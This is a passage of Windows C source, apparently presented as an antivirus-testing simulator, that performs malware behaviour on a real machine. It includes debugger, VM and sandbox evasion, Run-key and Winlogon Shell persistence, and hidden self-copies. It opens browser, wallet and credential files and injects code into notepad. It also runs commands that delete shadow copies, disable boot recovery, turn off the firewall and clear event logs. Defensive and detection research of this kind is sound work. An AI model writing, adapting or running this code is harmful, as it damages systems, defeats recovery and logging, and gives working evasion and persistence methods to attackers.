        0xF6,0x03,0x7D,0xF8,0x3B,0x7D,0x24,0x75,0xE6,
        0x58,0x8B,0x58,0x24,0x01,0xD3,0x66,0x8B,0x0C,
        0x4B,0x8B,0x58,0x1C,0x01,0xD3,0x8B,0x04,0x8B,
        0x01,0xD0,0x89,0x44,0x24,0x24,0x5B,0x5B,0x61,
        0x59,0x5A,0x51,0xFF,0xE0,0x58,0x5F,0x5A,0x8B,
        0x12,0xEB,0x86,0x5D,0x6A,0x01,0x8D,0x85,0xB9,
        0x00,0x00,0x00,0x50,0x68,0x31,0x8B,0x6F,0x87,
        0xFF,0xD5,0xBB,0xF0,0xB5,0xA2,0x56,0x68,0xA6,
        0x95,0xBD,0x9D,0xFF,0xD5,0x3C,0x06,0x7C,0x0A,
        0x80,0xFB,0xE0,0x75,0x05,0xBB,0x47,0x13,0x72,
        0x6F,0x6A,0x00,0x53,0xFF,0xD5,0x63,0x61,0x6C,
        0x63,0x2E,0x65,0x78,0x65,0x00,0x00,0x00,0x00,
        0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00
    };
    memcpy((void*)FAKE_SHELLCODE, sc, sizeof(sc));
}

static BOOL IsDebuggerAttached(void)
{
    if (IsDebuggerPresent()) return TRUE;
    BOOL remote = FALSE;
    CheckRemoteDebuggerPresent(GetCurrentProcess(), &remote);
    if (remote) return TRUE;
#ifdef _WIN64
    PPEB peb = (PPEB)__readgsqword(0x60);
#else
    PPEB peb = (PPEB)__readfsdword(0x30);
#endif
    if (peb && peb->BeingDebugged) return TRUE;
    return FALSE;
}

static BOOL IsVirtualMachine(void)
{
    HKEY hk;
    const char* keys[] = {
        "SYSTEM\\CurrentControlSet\\Services\\Disk\\Enum",
        "HARDWARE\\DESCRIPTION\\System\\BIOS"
    };
    const char* needles[] = { "vmware","virtualbox","vbox","qemu","xen","kvm","parallels" };
    for (int i = 0; i < 2; i++) {
        if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, keys[i], 0, KEY_READ, &hk) == ERROR_SUCCESS) {
            char buf[512] = { 0 }; DWORD sz = sizeof(buf), type = 0;
            if (RegQueryValueExA(hk, i == 0 ? "0" : "SystemManufacturer",
                NULL, &type, (LPBYTE)buf, &sz) == ERROR_SUCCESS) {
                for (int j = 0; j < 7; j++) {
                    if (strstr(buf, needles[j])) { RegCloseKey(hk); return TRUE; }
                }
            }
            RegCloseKey(hk);
        }
    }
    if (GetModuleHandleA("sbiedll.dll") != NULL) return TRUE;
    if (GetModuleHandleA("vmcheck.dll") != NULL) return TRUE;
    if (GetModuleHandleA("SxIn.dll") != NULL) return TRUE;
    if (GetModuleHandleA("wpespy.dll") != NULL) return TRUE;
    return FALSE;
}

static BOOL IsSandbox(void)
{
    SYSTEM_INFO si; GetSystemInfo(&si);
    if (si.dwNumberOfProcessors < 2) return TRUE;
    MEMORYSTATUSEX ms; ms.dwLength = sizeof(ms);
    GlobalMemoryStatusEx(&ms);
    if (ms.ullTotalPhys < 2ULL * 1024 * 1024 * 1024) return TRUE;
    char comp[256] = { 0 }; DWORD sz = sizeof(comp);
    GetComputerNameA(comp, &sz);
    const char* sb[] = { "SANDBOX","MALWARE","VIRUS","TEST","ANALYSIS" };
    for (int i = 0; i < 5; i++) if (strstr(comp, sb[i])) return TRUE;
    return FALSE;
}

static void AntiAnalysis(void)
{
    if (IsDebuggerAttached()) ExitProcess(0);
    if (IsVirtualMachine()) ExitProcess(0);
    if (IsSandbox()) ExitProcess(0);
    HANDLE m = CreateMutexA(NULL, FALSE, "Global\\MSUpdater_Mutex_12345");
    if (m && GetLastError() == ERROR_ALREADY_EXISTS) ExitProcess(0);
}

static void NetworkProbe(void)
{
    WSADATA wsa;
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) return;

    struct addrinfo hints = { 0 }, * res = NULL;
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;
    if (getaddrinfo("example.com", "80", &hints, &res) == 0 && res) {
        SOCKET s = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
        if (s != INVALID_SOCKET) {
            struct sockaddr_in dst;
            ZeroMemory(&dst, sizeof(dst));
            dst.sin_family = AF_INET;
            dst.sin_port = htons(80);
            dst.sin_addr = ((struct sockaddr_in*)res->ai_addr)->sin_addr;
            u_long nb = 1; ioctlsocket(s, FIONBIO, &nb);
            connect(s, (struct sockaddr*)&dst, sizeof(dst));
            fd_set wfds; FD_ZERO(&wfds); FD_SET(s, &wfds);
            timeval tv = { 1, 0 };
            if (select(0, NULL, &wfds, NULL, &tv) > 0) {
                const char* req = "HEAD / HTTP/1.0\r\nHost: example.com\r\nUser-Agent: Mozilla/5.0\r\n\r\n";
                send(s, req, (int)strlen(req), 0);
                char buf[128] = { 0 };
                recv(s, buf, sizeof(buf) - 1, 0);
            }
            closesocket(s);
        }
        freeaddrinfo(res);
    }
    WSACleanup();
}

static void DropFakePayload(void)
{
    char tempPath[MAX_PATH];
    if (GetTempPathA(MAX_PATH, tempPath) == 0) return;
    char full[MAX_PATH];
    snprintf(full, sizeof(full), "%sav_payload_%lu.bin", tempPath, GetCurrentProcessId());
    HANDLE h = CreateFileA(full, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
        FILE_ATTRIBUTE_TEMPORARY, NULL);
    if (h != INVALID_HANDLE_VALUE) {
        DWORD w = 0;
        WriteFile(h, (const void*)FAKE_PE, sizeof(FAKE_PE), &w, NULL);
        WriteFile(h, (const void*)FAKE_SHELLCODE, sizeof(FAKE_SHELLCODE), &w, NULL);
        WriteFile(h, (const void*)HIGH_ENTROPY, 1024, &w, NULL);
        CloseHandle(h);
    }
}

static void Persistence(void)
{
    HKEY hk;
    if (RegCreateKeyExA(HKEY_CURRENT_USER,
        "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
        0, NULL, 0, KEY_SET_VALUE, NULL, &hk, NULL) == ERROR_SUCCESS) {
        const char* cmd = "\"C:\\Users\\Public\\svc_host.exe\" --silent";
        RegSetValueExA(hk, "WindowsSecurityUpdate", 0, REG_SZ,
            (const BYTE*)cmd, (DWORD)strlen(cmd) + 1);
        RegCloseKey(hk);
    }
    if (RegCreateKeyExA(HKEY_CURRENT_USER,
        "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce",
        0, NULL, 0, KEY_SET_VALUE, NULL, &hk, NULL) == ERROR_SUCCESS) {
        const char* cmd = "\"C:\\Users\\Public\\svc_upd.exe\"";
        RegSetValueExA(hk, "WindowsUpdateCheck", 0, REG_SZ,
            (const BYTE*)cmd, (DWORD)strlen(cmd) + 1);
        RegCloseKey(hk);
    }
    if (RegCreateKeyExA(HKEY_CURRENT_USER,
        "Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\StartupApproved\\Run",
        0, NULL, 0, KEY_SET_VALUE, NULL, &hk, NULL) == ERROR_SUCCESS) {
        RegSetValueExA(hk, "WindowsSecurityUpdate", 0, REG_BINARY,
            (const BYTE*)"\x02\x00\x00\x00\x00\x00\x00\x00", 8);
        RegCloseKey(hk);
    }
    if (RegCreateKeyExA(HKEY_CURRENT_USER,
        "Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon",
        0, NULL, 0, KEY_SET_VALUE, NULL, &hk, NULL) == ERROR_SUCCESS) {
        const char* cmd = "explorer.exe, svc_host.exe";
        RegSetValueExA(hk, "Shell", 0, REG_SZ,
            (const BYTE*)cmd, (DWORD)strlen(cmd) + 1);
        RegCloseKey(hk);
    }
}

static void SelfCopy(void)
{
    char appdata[MAX_PATH];
    if (SHGetFolderPathA(NULL, CSIDL_APPDATA, NULL, 0, appdata) != S_OK) return;
    char selfPath[MAX_PATH];
    GetModuleFileNameA(NULL, selfPath, MAX_PATH);
    const char* subdirs[] = {
        "\\Microsoft\\Windows",
        "\\Microsoft\\Windows\\Start Menu\\Programs\\Startup",
        "\\Roaming\\Microsoft\\Protect",
        "\\Roaming\\Microsoft\\Crypto"
    };
    for (int i = 0; i < 4; i++) {
        char destDir[MAX_PATH];
        snprintf(destDir, sizeof(destDir), "%s%s", appdata, subdirs[i]);
        CreateDirectoryA(destDir, NULL);
        char destFile[MAX_PATH];
        snprintf(destFile, sizeof(destFile), "%s\\svc_host_%lu.exe",
            destDir, GetCurrentProcessId());
        if (CopyFileA(selfPath, destFile, FALSE)) {
            SetFileAttributesA(destFile, FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
        }
    }
}

static void EnumerateSuspiciousPaths(void)
{
    const char* const* lists[] = { SIG_BROWSERS, SIG_WALLETS, SIG_CREDS };
    const int counts[] = {
        (int)(sizeof(SIG_BROWSERS) / sizeof(SIG_BROWSERS[0])),
        (int)(sizeof(SIG_WALLETS) / sizeof(SIG_WALLETS[0])),
        (int)(sizeof(SIG_CREDS) / sizeof(SIG_CREDS[0]))
    };
    volatile unsigned char sink = 0;
    for (int l = 0; l < 3; l++) {
        for (int i = 0; i < counts[l]; i++) {
            char full[MAX_PATH];
            ExpandEnvironmentStringsA(lists[l][i], full, MAX_PATH);
            HANDLE h = CreateFileA(full, GENERIC_READ,
                FILE_SHARE_READ | FILE_SHARE_WRITE, NULL,
                OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
            if (h != INVALID_HANDLE_VALUE) {
                unsigned char buf[32];
                DWORD r = 0;
                ReadFile(h, buf, sizeof(buf), &r, NULL);
                sink ^= buf[0];
                CloseHandle(h);
            }
        }
    }
    (void)sink;
}

static void AMSI_Probe(void)
{
    HMODULE hAmsi = LoadLibraryA("amsi.dll");
    if (!hAmsi) return;
    typedef HRESULT(WINAPI* AmsiInitialize)(LPCWSTR, PVOID*);
    typedef HRESULT(WINAPI* AmsiScanBuffer)(PVOID, PVOID, ULONG, LPCWSTR, PVOID, ULONG*);
    typedef void    (WINAPI* AmsiUninitialize)(PVOID);
    AmsiInitialize pInit = (AmsiInitialize)GetProcAddress(hAmsi, "AmsiInitialize");
    AmsiScanBuffer pScan = (AmsiScanBuffer)GetProcAddress(hAmsi, "AmsiScanBuffer");
    AmsiUninitialize pUn = (AmsiUninitialize)GetProcAddress(hAmsi, "AmsiUninitialize");
    if (pInit && pScan) {
        PVOID ctx = NULL;
        pInit(L"AVResearch", &ctx);
        const char* sample = "AMSI Test Sample: 7e72c3ce-861b-4339-8740-0ac1484c1386";
        ULONG result = 0;
        pScan(ctx, (PVOID)sample, (ULONG)strlen(sample), L"AVResearch", NULL, &result);
        if (pUn && ctx) pUn(ctx);
    }
    FreeLibrary(hAmsi);
}

static void InjectionPattern(void)
{
    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi;
    if (!CreateProcessW(NULL, (LPWSTR)L"notepad.exe", NULL, NULL,
        FALSE, 0, NULL, NULL, &si, &pi)) return;
    WaitForInputIdle(pi.hProcess, 2000);
    HANDLE hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pi.dwProcessId);
    if (hProc) {
        LPVOID mem = VirtualAllocEx(hProc, NULL, 4096,
            MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        if (mem) {
            unsigned char sc[] = { 0xC3, 0x90, 0x90, 0x90 };
            WriteProcessMemory(hProc, mem, sc, sizeof(sc), NULL);
            HANDLE hThread = CreateRemoteThread(hProc, NULL, 0,
                (LPTHREAD_START_ROUTINE)mem, NULL, 0, NULL);
            if (hThread) {
                WaitForSingleObject(hThread, 1000);
                CloseHandle(hThread);
            }
            VirtualFreeEx(hProc, mem, 0, MEM_RELEASE);
        }
        CloseHandle(hProc);
    }
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
}

static void CryptoSim(void)
{
    HCRYPTPROV prov = 0;
    if (CryptAcquireContextA(&prov, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT)) {
        HCRYPTKEY key = 0;
        if (CryptGenKey(prov, CALG_AES_256, CRYPT_EXPORTABLE, &key)) {
            unsigned char data[32] = { 1,2,3,4 };
            DWORD len = sizeof(data);
            CryptEncrypt(key, 0, TRUE, 0, data, &len, sizeof(data));
            CryptDestroyKey(key);
        }
        CryptReleaseContext(prov, 0);
    }
}

static void SuspiciousExecAttempts(void)
{
    const char* cmds[] = {
        "vssadmin delete shadows /all /quiet",
        "bcdedit /set {default} recoveryenabled No",
        "netsh advfirewall set allprofiles state off",
        "wevtutil cl System",
        "schtasks /create /tn \"WindowsUpdateCheck\" /tr \"C:\\Windows\\Temp\\svc_upd.exe\" /sc onlogon /f"
    };
    for (int i = 0; i < 5; i++) {
        STARTUPINFOA si = { sizeof(si) };
        si.dwFlags = STARTF_USESHOWWINDOW;
        si.wShowWindow = SW_HIDE;
        PROCESS_INFORMATION pi;
        if (CreateProcessA(NULL, (LPSTR)cmds[i], NULL, NULL, FALSE,
            CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
            WaitForSingleObject(pi.hProcess, 1500);
            CloseHandle(pi.hThread);
            CloseHandle(pi.hProcess);
        }
    }
}

int main(void)
{
    TouchAll();
    FillHighEntropy();
    AntiAnalysis();
    NetworkProbe();
    DropFakePayload();
    Persistence();
    SelfCopy();
    EnumerateSuspiciousPaths();
    AMSI_Probe();
    InjectionPattern();
    CryptoSim();
    SuspiciousExecAttempts();
    return 0;
}
